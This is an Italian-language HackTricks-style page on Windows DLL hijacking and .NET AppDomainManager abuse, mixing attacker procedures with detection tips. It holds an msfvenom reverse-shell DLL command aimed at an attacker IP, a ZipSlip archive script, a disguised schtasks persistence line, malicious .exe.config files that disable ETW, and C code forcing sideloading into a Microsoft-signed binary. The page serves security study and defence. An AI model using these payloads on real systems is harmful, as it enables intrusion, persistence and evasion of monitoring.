# DLL Hijacking

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Il DLL Hijacking consiste nell’indurre un’applicazione attendibile a caricare una DLL malevola. Il termine comprende diverse tecniche, tra cui **DLL Spoofing, Injection e Side-Loading**. Viene utilizzato principalmente per eseguire codice, ottenere persistenza e, meno frequentemente, elevare i privilegi. Sebbene qui l’attenzione sia rivolta all’elevazione dei privilegi, il metodo di hijacking rimane lo stesso indipendentemente dall’obiettivo.

### <span class="translation-source-anchor" id="common-techniques"></span>Tecniche comuni

Esistono diversi metodi di DLL hijacking, la cui efficacia dipende dalla strategia con cui l’applicazione carica le DLL:<sup>[[4]](#references)</sup>

1. **Sostituzione delle DLL**: sostituire una DLL autentica con una malevola, eventualmente usando il DLL Proxying per preservare le funzionalità della DLL originale.
2. **Hijacking dell’ordine di ricerca delle DLL**: collocare la DLL malevola in un percorso di ricerca che precede quello della DLL legittima, sfruttando il modo in cui l’applicazione effettua la ricerca.
3. **Phantom DLL Hijacking**: creare una DLL malevola che l’applicazione carichi credendola una DLL necessaria ma inesistente.
4. **Reindirizzamento delle DLL**: modificare parametri di ricerca come `%PATH%` o i file `.exe.manifest` / `.exe.local` per indirizzare l’applicazione verso la DLL malevola.
5. **Sostituzione delle DLL WinSxS**: sostituire la DLL legittima con una controparte malevola nella directory WinSxS, un metodo spesso associato al DLL side-loading.
6. **DLL Hijacking tramite percorso relativo**: collocare la DLL malevola in una directory controllata dall’utente insieme a una copia dell’applicazione, con una tecnica simile al Binary Proxy Execution.

Un’applicazione può anche implementare un **proprio loader di DLL**. Un processo con privilegi elevati può enumerare una sottodirectory come `Libraries` o `Plugins` e passare una DLL selezionata a un componente ausiliario, indipendentemente dal normale ordine di ricerca delle DLL di Windows. Se un altro account può creare file in quella specifica directory, consideralo un elemento da verificare: accerta l’identità del processo, l’ACL effettiva della directory, la regola di selezione dei file e l’esistenza di un’operazione di caricamento raggiungibile. Il fatto che una directory accanto a un eseguibile sia scrivibile non dimostra che il processo carichi DLL da quella directory.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Import grafting dei PE dopo l’installazione

Nel side-loading classico, il PE attendibile resta invariato e l’attacco sfrutta la risoluzione del nome della DLL. L’**import grafting**, invece, modifica un PE già caricato dal programma attendibile. L’attaccante aggiunge un descrittore di importazione e le relative voci di ricerca/IAT per una DLL sotto il suo controllo. Quando Windows risolve ricorsivamente tale dipendenza, mappa la DLL aggiunta ed esegue il suo codice di inizializzazione all’interno del processo, che per il resto è legittimo. Si tratta di una modifica del PE su disco, non della stessa operazione con cui si sostituisce un puntatore a funzione di una IAT attiva mediante un hook a runtime.<sup>[[31]](#references)[[32]](#references)</sup>

Il PE modificato può essere una DLL intermedia del fornitore anziché l’eseguibile avviato dall’utente o da Task Scheduler. Una sequenza riutilizzabile è la seguente:<sup>[[32]](#references)</sup>

1. Copiare l’eseguibile legittimo e le sue dipendenze in una directory controllata dall’attaccante.
2. Modificare le strutture di importazione di una dipendenza affinché facciano riferimento alla DLL malevola, preservando le esportazioni previste e il normale funzionamento della dipendenza.
3. Configurare un avvio automatico o un’attività pianificata per avviare l’eseguibile legittimo. Il loader mappa la dipendenza alterata e poi la DLL appena aggiunta alle importazioni. Per l’enumerazione delle attività, consulta [Elevazione dei privilegi tramite avvii automatici](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks).
4. Evitare operazioni dispendiose in `DllMain`; il loader osservato ha creato un thread di lavoro e vi ha proseguito la decrittazione suddivisa in fasi.

Questo scenario differisce da una compromissione della supply chain del fornitore quando il pacchetto del fornitore è integro e la modifica delle importazioni avviene dopo l’installazione. Analizza ogni modulo nella directory usata per la preparazione, non soltanto l’EXE ospite: confronta gli elenchi delle importazioni e gli hash delle dipendenze con quelli di un’installazione sicuramente integra, verifica le firme e indaga sui binari del fornitore avviati da percorsi scrivibili inattesi, come `C:\ProgramData`. Un’attività pianificata che punta alla copia di un programma di segnalazione degli arresti anomali o di aggiornamento in una directory del genere è un punto di partenza particolarmente utile per l’indagine.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager hijacking (`<exe>.config` + assembly dell’attaccante)

Il DLL sideloading classico non è l’unico modo per far caricare codice dell’attaccante a un processo **.NET Framework** attendibile. Se l’eseguibile di destinazione è un’applicazione **gestita**, il CLR consulta anche un **file di configurazione dell’applicazione** che prende il nome dall’eseguibile (per esempio `Setup.exe.config`). Tale file può definire un **AppDomainManager** personalizzato. Se la configurazione fa riferimento a un assembly controllato dall’attaccante e collocato accanto all’EXE, il CLR lo carica **prima del normale percorso di esecuzione del codice dell’applicazione** e lo esegue all’interno del processo attendibile.<sup>[[24]](#references)</sup>

Secondo lo schema di configurazione di Microsoft .NET Framework, devono essere presenti sia `<appDomainManagerAssembly>` sia `<appDomainManagerType>` affinché venga utilizzato il manager personalizzato.<sup>[[16]](#references)[[17]](#references)</sup>

Configurazione minima:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Gestore minimale:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Note pratiche:
- Questa tecnica è **specifica di .NET Framework**. Dipende dall'analisi della configurazione da parte del CLR, non dall'ordine di ricerca delle DLL di Win32.
- L'host deve essere effettivamente un **EXE gestito**. Per una verifica rapida: `sigcheck -m target.exe`, `corflags target.exe`, oppure controlla la presenza del **CLR Runtime Header** nei metadati PE.
- Il nome del file di configurazione deve corrispondere esattamente a quello dell'eseguibile (`<binary>.config`) e di solito il file si trova **accanto all'EXE**.
- È utile con **binari firmati da Microsoft o da un fornitore** perché l'EXE attendibile rimane intatto mentre l'assembly gestito malevolo viene eseguito nel suo processo.
- Se disponi già di una directory dell'installer o degli aggiornamenti in cui puoi scrivere, l'hijacking di AppDomainManager può essere usato come **prima fase**, seguito dal classico DLL sideloading o dal caricamento riflessivo nelle fasi successive.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Tipo AppDomainManager firmato usato come gadget tramite un file di configurazione

Il consueto hijacking della configurazione di AppDomainManager descritto sopra punta a un assembly dell'attaccante. Un percorso diverso in .NET Framework usa un **assembly firmato**, collocato accanto all'host o comunque risolvibile, il cui tipo manager legge dati ausiliari controllati dall'attaccante. L'attaccante deve comunque poter controllare il file `.exe.config` adiacente all'host gestito e i file secondari; la firma dell'assembly selezionato non rende sicuri i dati di configurazione che riceve. Il meccanismo di configurazione fa parte del comportamento consolidato di AppDomainManager, mentre la concatenazione tramite tipo firmato descritta di seguito è stata osservata nell'analisi di NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

In questa catena, la configurazione seleziona `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` da `Microsoft.HostIntegration.Connectors`. Durante l'inizializzazione cerca `fabric.config` nella directory dell'applicazione. Una voce `customType` indica `System.Resources.ResXResourceSet` e fornisce `Resources.resx` come argomento del suo costruttore, raggiungendo un parser di risorse senza distribuire una DLL manager creata dall'attaccante. Questo richiede che l'assembly firmato relativo ad AppFabric e le classi del framework indicate siano risolvibili sul sistema bersaglio; non è una proprietà universale di qualsiasi EXE gestito.<sup>[[35]](#references)</sup> Un AppDomainManager configurato richiede inoltre un'applicazione con attendibilità totale; in caso contrario, il CLR genera `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Il contenuto `Resources.resx` è il punto in cui avviene la deserializzazione, non un semplice file di dati; vedi [Da RESX a BinaryFormatter e XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Nella fase documentata, il loader XAML ricavava inoltre la propria chiave AES dall'hash SHA-256 dell'**intera riga di comando dell'host convertita in minuscolo** e usava i primi 16 byte del blob decodificato come IV. Se si riproduce l'esecuzione dei file con una riga di comando diversa, la decifratura fallisce quindi prima che venga caricato il file XAML successivo.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager come downloader e avvio iniziale tramite attività pianificata

Una modalità di intrusione concreta consiste nell'affiancare all'EXE gestito attendibile sia un `*.config` malevolo sia una DLL AppDomainManager malevola che agisce soltanto come **piccolo bootstrapper**:<sup>[[25]](#references)</sup>

1. L'utente avvia un installer o un programma di aggiornamento .NET firmato da un percorso plausibile, come `%USERPROFILE%\Downloads`.
2. La configurazione adiacente fa sì che il CLR carichi l'assembly dell'attaccante **prima** che inizi la logica dell'applicazione legittima.
3. Il manager malevolo esegue un **controllo del percorso** (per esempio, prosegue solo se l'EXE host viene eseguito da `Downloads` e consente l'esecuzione della seconda fase solo da `%LOCALAPPDATA%`).
4. Se il controllo riesce, scarica il payload effettivo in un percorso scrivibile dall'utente, come `%LOCALAPPDATA%\PerfWatson2.exe`, e imposta la persistenza con un'attività pianificata.

Perché questa variante è importante:
- L'EXE host firmato rimane invariato, quindi un'analisi preliminare che calcola l'hash soltanto del binario principale potrebbe non rilevare la compromissione.
- Una semplice **tecnica anti-analisi basata sul percorso** è comune: spostare la triade ZIP/EXE/DLL sul Desktop, in Temp o in un percorso di sandbox può interrompere intenzionalmente la catena.
- La DLL AppDomainManager della prima fase può rimanere piccola e poco appariscente, mentre l'impianto effettivo viene recuperato in seguito.

Esempio minimo di persistenza osservato frequentemente con questa modalità:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Note:
- ` /rl highest` indica il **livello di privilegi più alto disponibile** per quell’utente o quella sessione; da solo non garantisce un’escalation a SYSTEM.
- Questa tecnica è spesso classificata più correttamente come **esecuzione/persistenza tramite abuso della configurazione .NET** che come classico hijacking dell’ordine di ricerca di una DLL mancante, anche se gli operatori spesso combinano entrambe le tecniche.

Indicatori utili per il rilevamento:
- Eseguibili .NET firmati avviati da **percorsi di estrazione ZIP**, `Downloads`, `%TEMP%` o altre cartelle scrivibili dall’utente, con un `<exe>.config` **nella stessa directory**.
- Nuove attività pianificate la cui azione punta a `%LOCALAPPDATA%`, `%APPDATA%` o `Downloads` e i cui nomi imitano quelli dei programmi di aggiornamento di browser o fornitori.
- Processi bootstrap gestiti di breve durata che scaricano immediatamente un altro EXE e poi avviano `schtasks.exe`.
- Campioni che terminano prematuramente se il percorso dell’eseguibile non corrisponde a una directory prevista nel profilo utente.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Hijacking di un’attività pianificata esistente per riavviare la catena di sideloading

Per individuare la persistenza, non cercare soltanto la **creazione di una nuova attività**. Alcuni gruppi responsabili di intrusioni attendono che un programma di installazione legittimo crei una **normale attività di aggiornamento**, quindi **riscrivono l’azione dell’attività** affinché il nome, l’autore e il trigger esistenti continuino ad apparire familiari a chi si occupa della difesa.

Procedura riutilizzabile:
1. Installa o esegui il software legittimo e individua l’attività che crea normalmente.
2. Esporta l’XML dell’attività e annota i valori correnti di `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Sostituisci soltanto l’azione, in modo che l’attività avvii il tuo **EXE host attendibile** da una directory di staging scrivibile dall’utente; l’EXE caricherà quindi il payload effettivo tramite sideloading o AppDomain.
4. Registra nuovamente l’attività con lo stesso nome, invece di creare un nuovo artefatto di persistenza evidente.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Perché è più furtiva:
- Il nome dell’attività può continuare a sembrare legittimo (per esempio, quello di un programma di aggiornamento di un fornitore).
- È il **servizio Utilità di pianificazione** ad avviarla, quindi la verifica dei processi padre e antenati rileva spesso la catena di pianificazione prevista anziché `explorer.exe`.
- I team DFIR che cercano soltanto **nuovi nomi di attività** potrebbero non rilevare un’attività la cui registrazione esisteva già, ma la cui azione ora punta a `%LOCALAPPDATA%`, `%APPDATA%` o a un altro percorso controllato dall’attaccante.

Punti di partenza rapidi per la ricerca:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Confronta l’XML di `C:\Windows\System32\Tasks\*` e i metadati di `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` con una baseline.
- Genera un avviso quando un’**attività di aggiornamento apparentemente appartenente a un fornitore** viene eseguita da **directory scrivibili dall’utente** o avvia un EXE .NET con un file `*.config` nella stessa directory.

> [!TIP]
> Per una catena passo dopo passo che combina staging HTML, configurazioni AES-CTR e impianti .NET con il DLL sideloading, esamina il flusso di lavoro seguente.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Legare una fase caricata tramite side-loading alla riga di comando del servizio

Una DLL caricata tramite side-loading può richiedere più dell’EXE host previsto e del nome della DLL. Mandiant ha descritto un loader che lega la decrittazione del payload a un argomento della riga di comando e al nome dell’eseguibile host.<sup>[[33]](#references)</sup> In una successiva catena basata su un servizio, una copia di un host legittimo caricava un file `mscoree.dll` adiacente, che esportava `LockClrVersion` e decrittava la fase incorporata solo dopo aver derivato una chiave AES-128 dall’argomento del servizio e dal nome base dell’eseguibile host. Ogni input veniva troncato o riempito con byte NUL fino a 16 byte; la chiave risultante, calcolata byte per byte, era `argument XOR embedded_key XOR executable_basename`, dopodiché il payload veniva decrittato con AES-CBC senza padding. Rinominare l’host o avviarlo senza l’argomento previsto cambia la chiave e impedisce la decrittazione di questa fase, anche se la DLL viene comunque caricata. Mantieni esattamente l’argomento della riga di comando e il nome base quando riproduci o analizzi questa variante.<sup>[[34]](#references)</sup>

Questo è un **meccanismo di attivazione del payload aggiunto al normale DLL side-loading**, non una nuova regola sull’ordine di ricerca delle DLL né, di per sé, una tecnica di escalation dei privilegi. Il contesto di sicurezza del servizio determina il livello di privilegi risultante. Il [flusso di lavoro C2 tramite issue/file di GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) documenta separatamente il successivo meccanismo di trasporto.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Individuazione delle DLL mancanti

Il modo più comune per trovare DLL mancanti in un sistema è eseguire [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) di sysinternals, **impostando** i **seguenti 2 filtri**:

![Tecniche comuni - Individuazione delle DLL mancanti: il modo più comune per trovare DLL mancanti in un sistema è eseguire procmon di sysinternals, impostando i seguenti 2 filtri](<../../../images/image (961).png>)

![Tecniche comuni - Individuazione delle DLL mancanti: il modo più comune per trovare DLL mancanti in un sistema è eseguire procmon di sysinternals, impostando i seguenti 2 filtri](<../../../images/image (230).png>)

e visualizzare soltanto l’**attività del file system**:

![Tecniche comuni - Individuazione delle DLL mancanti: e visualizzare soltanto l’attività del file system](<../../../images/image (153).png>)

Se cerchi **DLL mancanti in generale**, **lascia** la cattura in esecuzione per alcuni **secondi**.\
Se cerchi una **DLL mancante in un eseguibile specifico**, imposta un altro filtro, ad esempio **"Process Name" "contains" `<exec name>`**, esegui l’eseguibile e interrompi la cattura degli eventi.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Sfruttamento delle DLL mancanti

Per ottenere privilegi più elevati, cerca una **DLL che un processo con privilegi elevati tenta di caricare** da un percorso in cui puoi scrivere. Può accadere quando controlli una directory esaminata prima di quella che contiene la DLL legittima, oppure quando la DLL richiesta non esiste e puoi scrivere in una delle directory esaminate.

### <span class="translation-source-anchor" id="dll-search-order"></span>Ordine di ricerca delle DLL

**Nella** [**documentazione Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **puoi trovare informazioni specifiche su come vengono caricate le DLL.**

Le **applicazioni Windows** cercano le DLL seguendo una serie di **percorsi di ricerca predefiniti**, in un ordine preciso. Il DLL hijacking si verifica quando una DLL dannosa viene collocata strategicamente in una di queste directory, in modo che venga caricata prima della DLL autentica. Una soluzione per impedirlo consiste nell’assicurarsi che l’applicazione usi percorsi assoluti quando fa riferimento alle DLL di cui ha bisogno.

Di seguito puoi vedere l’**ordine di ricerca delle DLL nei sistemi a 32 bit**:

1. La directory da cui è stata caricata l’applicazione.
2. La directory di sistema. Usa la funzione [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) per ottenere il percorso di questa directory. (_C:\Windows\System32_)
3. La directory di sistema a 16 bit. Non esiste una funzione che ne restituisca il percorso, ma viene comunque esaminata. (_C:\Windows\System_)
4. La directory di Windows. Usa la funzione [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) per ottenere il percorso di questa directory.
   1. (_C:\Windows_)
5. La directory corrente.
6. Le directory elencate nella variabile d’ambiente PATH. Tieni presente che non è incluso il percorso specifico dell’applicazione indicato dalla chiave di registro **App Paths**. La chiave **App Paths** non viene usata per determinare il percorso di ricerca delle DLL.

Questo è l’ordine di ricerca **predefinito** con **SafeDllSearchMode** abilitato. Quando è disabilitato, la directory corrente passa al secondo posto. Per disabilitare questa funzionalità, crea il valore di registro **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** e impostalo a 0 (per impostazione predefinita è abilitata).

Se la funzione [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) viene chiamata con **LOAD_WITH_ALTERED_SEARCH_PATH**, la ricerca inizia nella directory del modulo eseguibile che **LoadLibraryEx** sta caricando.

Infine, una DLL può essere caricata tramite un percorso assoluto anziché tramite il nome. In quel caso, Windows cerca la DLL stessa soltanto in quel percorso; le dipendenze richieste per nome seguono comunque l’ordine di ricerca applicabile.

Esistono altri modi per modificare l’ordine di ricerca, ma non li spiegherò qui.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Concatenare una scrittura arbitraria di file con lo hijacking di una DLL mancante

**Tecnica correlata:** [cambio di mount point regolato da oplock contro una procedura di correzione eseguita con privilegi elevati](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Usa i filtri di **ProcMon** (`Process Name` = EXE di destinazione, `Path` termina con `.dll`, `Result` = `NAME NOT FOUND`) per raccogliere i nomi delle DLL che il processo cerca ma non riesce a trovare.<sup>[[14]](#references)</sup>
2. Se il binario viene eseguito secondo una **pianificazione o come servizio**, una DLL con uno di quei nomi collocata nella **directory dell’applicazione** (voce n. 1 dell’ordine di ricerca) verrà caricata alla successiva esecuzione. Nel caso di uno scanner .NET, il processo cercava `hostfxr.dll` in `C:\samples\app\` prima di caricare la copia effettiva da `C:\Program Files\dotnet\fxr\...`.
3. Crea una DLL contenente un payload (per esempio una reverse shell) con una qualsiasi esportazione: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Se la tua primitiva è una **scrittura arbitraria in stile ZipSlip**, crea un archivio ZIP la cui voce esca dalla directory di estrazione, così che la DLL finisca nella cartella dell’applicazione:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Consegna l’archivio alla casella di posta o alla condivisione monitorata; quando l’attività pianificata riavvia il processo, questo carica la DLL malevola ed esegue il tuo codice con l’account del servizio.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Posizionamento in una directory di side-loading delle DLL tramite configurazione

Una **configurazione delle risorse** recuperata da remoto, non soltanto un manifest di aggiornamento dell’eseguibile, può determinare dove un client salva i file scaricati. Nelle versioni interessate di Sogou Input Method per Windows precedenti alla 16.10, `SGTool.exe --appid=scdreg -update` recuperava tramite HTTP la configurazione delle icone dei dizionari personalizzati. La risposta usava AES-256-CBC con una chiave e un IV incorporati in `SGTool.exe`, quindi la cifratura non autenticava il server. Un attaccante che controllasse la risoluzione DNS o la risposta HTTP poteva fornire una configurazione cifrata sostitutiva. I suoi URL di download, i corrispondenti valori `md5` e i campi di destinazione `icon` potevano essere modificati insieme; il checksum convalidava i file scelti dall’attaccante anziché la loro provenienza dal fornitore.<sup>[[36]](#references)</sup>

Segui la catena **campo di configurazione → file salvato → evento che attiva l’esecuzione**. In questo caso, le voci delle icone contraffatte salvavano un eseguibile firmato come `\SogouInput\Components\SogouComMgr.exe` e una DLL come `\SogouInput\Components\libcef.dll`. Una successiva installazione o un successivo caricamento del componente avviava il manager sostituito, che caricava la DLL adiacente. In alternativa, il manager legittimo poteva avviare l’eseguibile helper predisposto da una directory `\Components\biz_center\<version_number>\` con versione quando gestiva `-invoke BizCenterComBundle BizCenterCom`; l’helper caricava quindi tramite side-loading la DLL vicina. Queste vie non possono essere usate contemporaneamente: la prima sostituisce il manager necessario alla seconda. Entrambe possono compromettere il funzionamento dell’applicazione e una nuova versione del componente può aggirare la directory con versione in cui sono stati predisposti i file. L’esecuzione avviene nel contesto del componente, non necessariamente con privilegi elevati. Per il relativo limite di sicurezza dovuto a metadati e checksum non autenticati, vedi [dirottamento dell’aggiornamento automatico](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Forzare il side-loading tramite RTL_USER_PROCESS_PARAMETERS.DllPath

Un modo avanzato per influenzare in modo deterministico il percorso di ricerca delle DLL di un processo appena creato consiste nell’impostare il campo DllPath in RTL_USER_PROCESS_PARAMETERS quando si crea il processo con le API native di ntdll. Indicando qui una directory controllata dall’attaccante, si può costringere un processo bersaglio che risolve per nome una DLL importata (senza un percorso assoluto e senza usare i flag di caricamento sicuro) a caricare una DLL malevola da quella directory.

Concetto chiave
- Crea i parametri del processo con RtlCreateProcessParametersEx e fornisci un DllPath personalizzato che punti alla cartella sotto il tuo controllo (ad esempio, la directory in cui si trova il tuo dropper/unpacker).
- Crea il processo con RtlCreateUserProcess. Quando il binario bersaglio risolve una DLL per nome, il loader consulterà il DllPath fornito durante la risoluzione, consentendo un side-loading affidabile anche quando la DLL malevola non si trova nella stessa directory dell’EXE bersaglio.

Note/limitazioni
- Questo influisce sul processo figlio che viene creato; è diverso da SetDllDirectory, che influisce solo sul processo corrente.
- Il bersaglio deve importare o caricare con LoadLibrary una DLL per nome (senza un percorso assoluto e senza usare LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Le KnownDLLs e i percorsi assoluti codificati non possono essere dirottati. Gli export inoltrati e SxS possono modificare l’ordine di precedenza.

Esempio minimo in C (ntdll, stringhe wide, gestione degli errori semplificata):

<details>
<summary>Esempio completo in C: forzare il side-loading di DLL tramite RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Esempio di utilizzo operativo
- Inserisci una xmllite.dll malevola (che esporti le funzioni richieste o faccia da proxy verso quella autentica) nella tua directory DllPath.
- Avvia un binario firmato che, come noto, cerca xmllite.dll per nome usando la tecnica descritta sopra. Il loader risolve l'importazione tramite il DllPath fornito e carica la tua DLL tramite sideloading.

Questa tecnica è stata osservata in attacchi reali per realizzare catene di sideloading a più fasi: un launcher iniziale deposita una DLL ausiliaria, che poi avvia un binario firmato da Microsoft, vulnerabile al dirottamento, con un DllPath personalizzato per forzare il caricamento della DLL dell'attaccante da una directory di staging.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Dirottamento di AppDomainManager .NET tramite `.exe.config`

Per i bersagli **.NET Framework**, il sideloading può avvenire **prima di `Main()`** senza modificare la memoria, sfruttando il file **`.exe.config`** adiacente all'applicazione. Invece di affidarsi soltanto all'ordine di ricerca delle DLL di Win32, l'attaccante colloca un EXE .NET legittimo accanto a una configurazione malevola e a uno o più assembly sotto il suo controllo.

La catena funziona così:<sup>[[15]](#references)[[22]](#references)</sup>
1. L'EXE host si avvia e **il CLR legge `<exe>.config`**.
2. La configurazione imposta **`<appDomainManagerAssembly>`** e **`<appDomainManagerType>`** affinché il runtime istanzi un `AppDomainManager` sotto il controllo dell'attaccante.
3. Il manager malevolo ottiene **l'esecuzione prima di `Main()`** all'interno del processo host attendibile.
4. La stessa configurazione può forzare il CLR a risolvere prima gli assembly locali (per esempio `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) e può indebolire la convalida e la telemetria del runtime senza modifiche inline.

Schema tipico di una campagna (l'esatta struttura di annidamento può variare in base alla direttiva e alla versione del CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Perché è utile:
- **`<probing privatePath="."/>`** mantiene la risoluzione degli assembly nella directory dell’applicazione, rendendo la cartella un punto prevedibile per il sideloading.<sup>[[18]](#references)</sup>
